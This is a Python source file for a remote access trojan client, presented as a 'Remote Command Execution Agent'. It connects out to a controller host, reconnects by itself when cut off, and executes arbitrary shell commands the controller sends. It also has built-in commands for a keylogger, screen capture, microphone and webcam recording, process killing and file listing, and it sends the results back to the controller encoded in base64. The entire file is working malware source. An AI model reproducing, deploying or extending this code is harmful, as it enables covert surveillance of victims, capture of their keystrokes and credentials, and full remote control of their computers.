#!/usr/bin/env python3
# Import necessary modules from Python's standard library and third-party packages
import os  # For interacting with the operating system
import sys  # For system-specific parameters and functions
import json  # For encoding and decoding JSON data
import time  # For time-related functions
import socket  # For network connections
import subprocess  # For running system commands
import threading  # For running code in parallel (not heavily used here)
import platform  # For getting information about the system
import base64  # For encoding/decoding binary data as text
import hashlib  # For creating unique IDs
import logging  # For logging messages to files and console
from datetime import datetime  # For working with dates and times
from pathlib import Path  # For working with file paths
import requests  # For making HTTP requests
import io  # For in-memory file operations
# Try to import optional packages for extra features
try:
    from PIL import ImageGrab  # For taking screenshots
except ImportError:
    ImageGrab = None  # If not available, set to None
try:
    import sounddevice as sd  # For recording audio
    import soundfile as sf  # For saving audio files
except ImportError:
    sd = None
    sf = None
try:
    import cv2  # For webcam access
except ImportError:
    cv2 = None
try:
    from pynput import keyboard  # For keylogging
except ImportError:
    keyboard = None
import psutil  # For process and system info

DEBUG = False  # Set to True to enable debug prints
# Debug print function for troubleshooting
# Only prints if DEBUG is True
# Shows the time and message

def debug_print(message, level="INFO"):
    if not DEBUG:
        return
    timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    print(f"[DEBUG-{level}] {timestamp}: {message}")
    sys.stdout.flush()

# Configure logging to write to both a file and the console
logging.basicConfig(
    level=logging.INFO,
    format='%(asctime)s - %(levelname)s - %(message)s',
    handlers=[
        logging.FileHandler('agent.log'),  # Log to agent.log file
        logging.StreamHandler()  # Log to the console
    ]
)
logger = logging.getLogger(__name__)

# The main class for the agent
class RemoteAgent:
    def __init__(self, tunnel_host, tunnel_port, agent_id=None):
        debug_print(f"Initializing RemoteAgent with tunnel_host={tunnel_host}, tunnel_port={tunnel_port}")
        self.tunnel_host = tunnel_host  # IP or hostname of the controller
        self.tunnel_port = tunnel_port  # Port number of the controller
        self.agent_id = agent_id or self._generate_agent_id()  # Unique ID for this agent
        self.running = False  # Whether the agent is running
        self.session_id = None  # Session ID assigned by the controller
        # Get information about the system (OS, user, etc.)
        self.system_info = self._get_system_info()
        self.command_history = []  # List to store history of commands run
        debug_print(f"Agent initialized with ID: {self.agent_id}")
        debug_print(f"System: {self.system_info['platform']} {self.system_info['version']}")
        logger.info(f"Agent initialized with ID: {self.agent_id}")
        logger.info(f"System: {self.system_info['platform']} {self.system_info['version']}")

    def _generate_agent_id(self):
        """Generate a unique ID for this agent based on system info"""
        system_info = f"{platform.node()}-{platform.machine()}-{platform.processor()}"
        agent_id = hashlib.md5(system_info.encode()).hexdigest()[:8]  # Short unique ID
        debug_print(f"Generated agent ID: {agent_id} from system info: {system_info}")
        return agent_id

    def _get_system_info(self):
        """Collect information about the system (OS, user, etc.)"""
        debug_print("Collecting system information")
        info = {
            'platform': platform.system(),  # Windows, Linux, etc.
            'version': platform.version(),  # OS version
            'machine': platform.machine(),  # Machine type
            'processor': platform.processor(),  # CPU info
            'hostname': platform.node(),  # Computer name
            'python_version': sys.version,  # Python version
            'cwd': os.getcwd(),  # Current working directory
            'user': os.getenv('USER', os.getenv('USERNAME', 'unknown')),  # Username
            'home': os.path.expanduser('~'),  # Home directory
            'timestamp': datetime.now().isoformat()  # Current time
        }
        debug_print(f"System info collected: {info}")
        return info

    def _execute_command(self, command, timeout=30):
        """Run a shell command and return the result"""
        try:
            logger.info(f"Executing command: {command}")
            # Choose the right shell for Windows or Linux
            if platform.system() == "Windows":
                shell_cmd = ["powershell", "-Command", command]
            else:
                shell_cmd = ["/bin/bash", "-c", command]
            debug_print(f"Using shell command: {shell_cmd}")
            # Start the command and wait for it to finish
            process = subprocess.Popen(
                shell_cmd,
                stdout=subprocess.PIPE,
                stderr=subprocess.PIPE,
                text=True
            )
            debug_print(f"Command process started with PID: {process.pid}")
            stdout, stderr = process.communicate(timeout=timeout)  # Get output and errors
            exit_code = process.returncode  # 0 means success
            debug_print(f"Command completed with exit code: {exit_code}")
            debug_print(f"STDOUT length: {len(stdout)}")
            debug_print(f"STDERR length: {len(stderr)}")
            result = {
                'command': command,
                'stdout': stdout,
                'stderr': stderr,
                'exit_code': exit_code,
                'timestamp': datetime.now().isoformat()
            }
            self.command_history.append(result)  # Save to history
            logger.info(f"Command completed with exit code: {exit_code}")
            return result
        except subprocess.TimeoutExpired:
            debug_print(f"Command timed out: {command}", level="ERROR")
            process.kill()
            return {
                'command': command,
                'stdout': '',
                'stderr': 'Command timed out',
                'exit_code': -1,
                'timestamp': datetime.now().isoformat()
            }
        except Exception as e:
            debug_print(f"Command execution error: {e}", level="ERROR")
            logger.error(f"Command execution error: {e}")
            return {
                'command': command,
                'stdout': '',
                'stderr': str(e),
                'exit_code': -1,
                'timestamp': datetime.now().isoformat()
            }

    def _send_data(self, sock, data):
        """Send data to the controller, with a length prefix so the other side knows how much to read"""
        try:
            message = json.dumps(data).encode('utf-8')  # Convert to JSON and bytes
            length = len(message)  # Get length
            debug_print(f"Sending data with length: {length}")
            sock.sendall(length.to_bytes(4, 'big'))  # Send length first (4 bytes)
            sock.sendall(message)  # Then send the actual data
            debug_print("Data sent successfully")
            return True
        except Exception as e:
            debug_print(f"Send error: {e}", level="ERROR")
            logger.error(f"Send error: {e}")
            return False

    def _receive_data(self, sock):
        """Receive data from the controller, using the length prefix to know how much to read"""
        try:
            # First, read 4 bytes for the length
            length_bytes = sock.recv(4)
            if not length_bytes:
                debug_print("No length bytes received")
                return None
            length = int.from_bytes(length_bytes, 'big')  # Convert bytes to integer
            debug_print(f"Receiving data with length: {length}")
            # Now read the actual data
            data = b''
            while len(data) < length:
                chunk = sock.recv(length - len(data))
                if not chunk:
                    debug_print("No data chunk received")
                    return None
                data += chunk
            received_data = json.loads(data.decode('utf-8'))  # Convert bytes to JSON
            debug_print(f"Received data type: {received_data.get('type', 'unknown')}")
            return received_data
        except Exception as e:
            import socket
            if isinstance(e, socket.timeout):
                # If it's just a timeout, return None (no data)
                return None
            debug_print(f"Receive error: {e}", level="ERROR")
            logger.error(f"Receive error: {e}")
            return None

    def _start_keylogger(self, sock=None, args=None):
        """Start keylogger using pynput"""
        if keyboard is None:
            return {'keylogger': 'pynput not available'}
        if hasattr(self, 'keylogger_listener') and self.keylogger_listener is not None:
            return {'keylogger': 'already running'}
        self.keylog = []
        def on_press(key):
            try:
                self.keylog.append(key.char)
            except AttributeError:
                self.keylog.append(str(key))
        self.keylogger_listener = keyboard.Listener(on_press=on_press)
        self.keylogger_listener.start()
        return {'keylogger': 'started'}

    def _stop_keylogger(self, sock=None, args=None):
        """Stop keylogger and return log"""
        if hasattr(self, 'keylogger_listener') and self.keylogger_listener is not None:
            self.keylogger_listener.stop()
            self.keylogger_listener = None
            log = ''.join(self.keylog) if hasattr(self, 'keylog') else ''
            return {'keylogger': 'stopped', 'log': log}
        return {'keylogger': 'not running'}

    def _get_keylog(self, sock=None, args=None):
        """Return current keylog"""
        log = ''.join(self.keylog) if hasattr(self, 'keylog') else ''
        return {'keylogger': 'log', 'log': log}

    def _start_process(self, sock=None, args=None):
        """Start a new process/application"""
        try:
            if not args or not args[0]:
                return {'error': 'No command provided'}
            # Join args to form the command string
            cmd = ' '.join(args)
            proc = subprocess.Popen(cmd, shell=True)
            return {'started': cmd, 'pid': proc.pid}
        except Exception as e:
            return {'error': str(e)}

    def _dispatch_shortcut(self, sock, command, args=None):
        """Dispatch shortcut commands"""
        args = args or []
        shortcuts = {
            'ss': (self._capture_screenshot, 'Capture a screenshot'),
            'mic': (self._record_microphone, 'Record audio from microphone'),
            'cam': (self._capture_webcam, 'Capture webcam video (mp4)'),
            'fm': (self._file_manager, 'File manager (list files)'),
            'kl_start': (self._start_keylogger, 'Start keylogger'),
            'kl_stop': (self._stop_keylogger, 'Stop keylogger'),
            'get_keys': (self._get_keylog, 'Get keylogger log'),
            'upload': (self._upload_file, 'Upload a file'),
            'download': (self._download_file, 'Download a file'),
            'ps': (self._list_processes, 'List running processes'),
            'kill': (self._kill_process, 'Kill process by PID'),
            'start': (self._start_process, 'Start a new process/application'),
            'help': (self._help_list, 'Show help list'),
        }
        if command.split()[0] in shortcuts:
            func, _ = shortcuts[command.split()[0]]
            # Pass the rest of the command as args
            return func(sock, command.split()[1:])
        else:
            return {'error': f'Unknown shortcut: {command}'}

    def _help_list(self, sock=None, args=None):
        """Return help list of shortcuts"""
        help_text = (
            "Available Shortcuts:\n"
            "ss         - Capture Screenshot\n"
            "mic        - Record Microphone Audio\n"
            "cam        - Capture Webcam Video (mp4)\n"
            "fm         - File Manager (list files)\n"
            "kl_start   - Start Keylogger\n"
            "kl_stop    - Stop Keylogger\n"
            "get_keys   - Get Keylogger Log\n"
            "upload     - Upload File\n"
            "download   - Download File\n"
            "ps         - List running processes\n"
            "kill <pid> - Kill process by PID\n"
            "start <cmd>- Start a new process/application\n"
            "help       - Show this help list\n"
        )
        return {'help': help_text}

    def _capture_screenshot(self, sock=None, args=None):
        """Capture screenshot and return as base64 string"""
        if ImageGrab is None:
            return {'error': 'PIL.ImageGrab not available'}
        try:
            img = ImageGrab.grab()
            buf = io.BytesIO()
            img.save(buf, format='PNG')
            img_b64 = base64.b64encode(buf.getvalue()).decode('utf-8')
            return {'screenshot': img_b64}
        except Exception as e:
            return {'error': str(e)}

    def _record_microphone(self, sock=None, args=None):
        """Record audio from microphone and return as base64 MP3"""
        if sd is None or sf is None:
            return {'error': 'sounddevice or soundfile not available'}
        try:
            from pydub import AudioSegment
            duration = 5  # seconds
            samplerate = 16000
            channels = 1
            audio = sd.rec(int(duration * samplerate), samplerate=samplerate, channels=channels, dtype='int16')
            sd.wait()
            buf = io.BytesIO()
            sf.write(buf, audio, samplerate, format='WAV')
            buf.seek(0)
            # Convert WAV to MP3 using pydub
            audio_segment = AudioSegment.from_wav(buf)
            mp3_buf = io.BytesIO()
            audio_segment.export(mp3_buf, format='mp3')
            audio_b64 = base64.b64encode(mp3_buf.getvalue()).decode('utf-8')
            return {'audio': audio_b64, 'format': 'mp3'}
        except Exception as e:
            return {'error': str(e)}

    def _capture_webcam(self, sock=None, args=None):
        """Capture video from webcam and return as base64 MP4"""
        if cv2 is None:
            return {'error': 'cv2 not available'}
        try:
            duration = 5  # seconds
            fps = 20
            width, height = 640, 480
            cap = cv2.VideoCapture(0)
            if not cap.isOpened():
                return {'error': 'Webcam not accessible'}
            # Set resolution
            cap.set(cv2.CAP_PROP_FRAME_WIDTH, width)
            cap.set(cv2.CAP_PROP_FRAME_HEIGHT, height)
            # Use a temporary file to save the video
            import tempfile
            temp_file = tempfile.NamedTemporaryFile(suffix='.mp4', delete=False)
            temp_filename = temp_file.name
            temp_file.close()
            # Use mp4v codec for .mp4
            fourcc = cv2.VideoWriter_fourcc(*'mp4v')
            out = cv2.VideoWriter(temp_filename, fourcc, fps, (width, height))
            frame_count = int(duration * fps)
            for _ in range(frame_count):
                ret, frame = cap.read()
                if not ret:
                    break
                out.write(frame)
            cap.release()
            out.release()
            # Read the video file and encode as base64
            with open(temp_filename, 'rb') as f:
                video_b64 = base64.b64encode(f.read()).decode('utf-8')
            os.remove(temp_filename)
            return {'webcam_video': video_b64, 'format': 'mp4'}
        except Exception as e:
            return {'error': str(e)}

    def _file_manager(self, sock=None, args=None):
        """List files in current directory"""
        try:
            files = os.listdir(os.getcwd())
            return {'files': files}
        except Exception as e:
            return {'error': str(e)}

    def _upload_file(self, sock=None, args=None):
        """Upload file (stub)"""
        return {'upload': 'upload file feature not implemented'}

    def _download_file(self, sock=None, args=None):
        """Download file (stub)"""
        return {'download': 'download file feature not implemented'}

    def _list_processes(self, sock=None, args=None):
        """List running processes"""
        try:
            procs = []
            for p in psutil.process_iter(['pid', 'name', 'username']):
                procs.append({'pid': p.info['pid'], 'name': p.info['name'], 'user': p.info['username']})
            return {'processes': procs}
        except Exception as e:
            return {'error': str(e)}

    def _kill_process(self, sock=None, args=None):
        """Kill a process by PID"""
        try:
            pid = int(args[0]) if args else None
            if pid is None:
                return {'error': 'No PID provided'}
            p = psutil.Process(pid)
            p.terminate()
            return {'killed': pid}
        except Exception as e:
            return {'error': str(e)}

    def _handle_command(self, sock, command_data):
        """Handle incoming command from controller"""
        try:
            command = command_data.get('command', '')
            command_id = command_data.get('id', '')
            logger.info(f"Received command {command_id}: {command}")
            # Check for shortcut command
            shortcut_result = None
            if command in ['ss', 'mic', 'cam', 'fm', 'kl_start', 'kl_stop', 'upload', 'download', 'help', 'ps', 'kill']:
                shortcut_result = self._dispatch_shortcut(sock, command)
                # Debug: log screenshot size if present
                if command == 'ss' and 'screenshot' in shortcut_result:
                    debug_print(f"Screenshot base64 size: {len(shortcut_result['screenshot'])}")
                    logger.info(f"Screenshot base64 size: {len(shortcut_result['screenshot'])}")
                result = {
                    'command': command,
                    'stdout': json.dumps(shortcut_result),
                    'stderr': '',
                    'exit_code': 0 if 'error' not in shortcut_result else 1,
                    'timestamp': datetime.now().isoformat()
                }
            else:
                # Execute as shell command
                result = self._execute_command(command)
            result['command_id'] = command_id
            # Send result back
            response = {
                'type': 'command_result',
                'agent_id': self.agent_id,
                'session_id': self.session_id,
                'result': result
            }
            debug_print(f"Sending command result for command_id: {command_id}")
            self._send_data(sock, response)
        except Exception as e:
            debug_print(f"Command handling error: {e}", level="ERROR")
            logger.error(f"Command handling error: {e}")
            error_response = {
                'type': 'error',
                'agent_id': self.agent_id,
                'session_id': self.session_id,
                'error': str(e)
            }
            self._send_data(sock, error_response)
    
    def _send_heartbeat(self, sock):
        """Send heartbeat to maintain connection"""
        # Only print debug for heartbeat if DEBUG is True
        debug_print("Sending heartbeat")
        heartbeat = {
            'type': 'heartbeat',
            'agent_id': self.agent_id,
            'session_id': self.session_id,
            'timestamp': datetime.now().isoformat(),
            'system_info': self.system_info
        }
        return self._send_data(sock, heartbeat)
    
    def _establish_session(self, sock):
        """Establish session with controller"""
        debug_print("Establishing session with controller")
        session_data = {
            'type': 'session_init',
            'agent_id': self.agent_id,
            'system_info': self.system_info,
            'capabilities': ['command_execution', 'file_transfer', 'system_info']
        }
        
        debug_print(f"Sending session init data: {session_data}")
        if self._send_data(sock, session_data):
            debug_print("Session init data sent, waiting for response")
            response = self._receive_data(sock)
            debug_print(f"Received session response: {response}")
            if response and response.get('type') == 'session_ack':
                self.session_id = response.get('session_id')
                debug_print(f"Session established: {self.session_id}")
                logger.info(f"Session established: {self.session_id}")
                return True
        debug_print("Session establishment failed", level="ERROR")
        return False

    def run(self):
        """Main agent loop"""
        debug_print("Starting agent main loop")
        self.running = True
        reconnect_delay = 5
        while self.running:
            try:
                debug_print(f"Connecting to tunnel at {self.tunnel_host}:{self.tunnel_port}")
                logger.info(f"Connecting to tunnel at {self.tunnel_host}:{self.tunnel_port}")
                with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as sock:
                    sock.settimeout(30)
                    debug_print("Attempting socket connection")
                    try:
                        sock.connect((self.tunnel_host, self.tunnel_port))
                    except Exception as e:
                        debug_print(f"Socket connection error: {e}", level="ERROR")
                        logger.error(f"Socket connection error: {e}")
                        raise
                    sock.settimeout(None)
                    debug_print("Connected to tunnel successfully")
                    logger.info("Connected to tunnel")
                    # Establish session
                    if not self._establish_session(sock):
                        debug_print("Failed to establish session, will retry", level="ERROR")
                        logger.error("Failed to establish session")
                        continue
                    # Main communication loop
                    last_heartbeat = time.time()
                    debug_print("Entering main communication loop")
                    while self.running:
                        try:
                            # Send heartbeat every 30 seconds
                            if time.time() - last_heartbeat > 30:
                                if not self._send_heartbeat(sock):
                                    debug_print("Heartbeat failed, breaking connection", level="ERROR")
                                    break
                                last_heartbeat = time.time()
                            # Check for incoming data
                            sock.settimeout(5)
                            try:
                                data = self._receive_data(sock)
                            except Exception as e:
                                debug_print(f"Error receiving data: {e}", level="ERROR")
                                logger.error(f"Error receiving data: {e}")
                                # Instead of breaking, just continue to keep the connection alive
                                continue
                            sock.settimeout(None)
                            if data:
                                try:
                                    if data.get('type') == 'command':
                                        self._handle_command(sock, data)
                                    elif data.get('type') == 'heartbeat_ack':
                                        debug_print("Received heartbeat acknowledgment")
                                    elif data.get('type') == 'disconnect':
                                        debug_print("Received disconnect command, stopping agent and closing connection")
                                        logger.info("Received disconnect command, stopping agent and closing connection")
                                        self.running = False
                                        break
                                except Exception as e:
                                    # Catch any error in command handling, log it, but do not exit
                                    debug_print(f"Error handling command: {e}", level="ERROR")
                                    logger.error(f"Error handling command: {e}")
                                    # Continue running, don't break the loop
                        except socket.timeout:
                            continue
                        except Exception as e:
                            # Catch any error in the main communication loop, log it, but do not exit
                            debug_print(f"Communication error (outer): {e}", level="ERROR")
                            logger.error(f"Communication error (outer): {e}")
                            # Continue running, don't break the loop
            except Exception as e:
                debug_print(f"Connection error: {e}", level="ERROR")
                logger.error(f"Connection error: {e}")
            if self.running:
                debug_print(f"Reconnecting in {reconnect_delay} seconds...")
                logger.info(f"Reconnecting in {reconnect_delay} seconds...")
                time.sleep(reconnect_delay)
                reconnect_delay = min(reconnect_delay * 2, 300)

    def stop(self):
        """Stop the agent"""
        debug_print("Stopping agent")
        self.running = False
        logger.info("Agent stopping...")

def get_controller_info_from_config(config_path="config.txt"):
    try:
        with open(config_path, "r") as f:
            line = f.readline().strip()
            if ':' in line:
                host, port = line.split(':')
                return host, int(port)
    except Exception as e:
        debug_print(f"Config file error: {e}", level="ERROR")
    return None, None

def get_controller_info_from_url(url):
    try:
        response = requests.get(url)
        response.raise_for_status()
        line = response.text.strip()
        if ':' in line:
            host, port = line.split(':')
            return host, int(port)
    except Exception as e:
        debug_print(f"Controller URL fetch error: {e}", level="ERROR")
    return None, None

def main():
    """Main entry point"""
    import argparse
    debug_print("Starting Remote Command Execution Agent")
    parser = argparse.ArgumentParser(description='Remote Command Execution Agent')
    parser.add_argument('--host', help='Tunnel host (controller IP)')
    parser.add_argument('--port', type=int, help='Tunnel port (controller port)')
    parser.add_argument('--agent-id', help='Custom agent ID')
    parser.add_argument('--controller-url', help='URL to fetch controller IP:port (optional)')
    args = parser.parse_args()
    host, port = None, None
    # 1. Command-line args
    if args.host and args.port:
        host, port = args.host, args.port
        debug_print(f"Using controller from command-line: {host}:{port}")
    else:
        # 2. Config file
        host, port = get_controller_info_from_config()
        if host and port:
            debug_print(f"Using controller from config.txt: {host}:{port}")
        else:
            # 3. Online link
            if args.controller_url:
                host, port = get_controller_info_from_url(args.controller_url)
                if host and port:
                    debug_print(f"Using controller from URL: {host}:{port}")
    if not (host and port):
        host = '192.168.0.124'
        port = 8080
        print(f"[NOTE]: ## Using by deafult controller from command-line: {host}:{port} ##")
        print(f"[NOTE]: ## To use custom controller, provide --host and --port arguments or config.txt file or --controller-url argument ##")
    debug_print(f"Agent arguments: host={host}, port={port}, agent_id={args.agent_id}")
    # Create and run agent
    agent = RemoteAgent(host or '192.168.0.124', port  or "8080" , args.agent_id)
    try:
        debug_print("Starting agent run loop")
        agent.run()
    except KeyboardInterrupt:
        debug_print("Received keyboard interrupt")
        logger.info("Received interrupt signal")
        agent.stop()
    except Exception as e:
        debug_print(f"Agent error: {e}", level="ERROR")
        logger.error(f"Agent error: {e}")
        sys.exit(1)

if __name__ == "__main__":
    main() 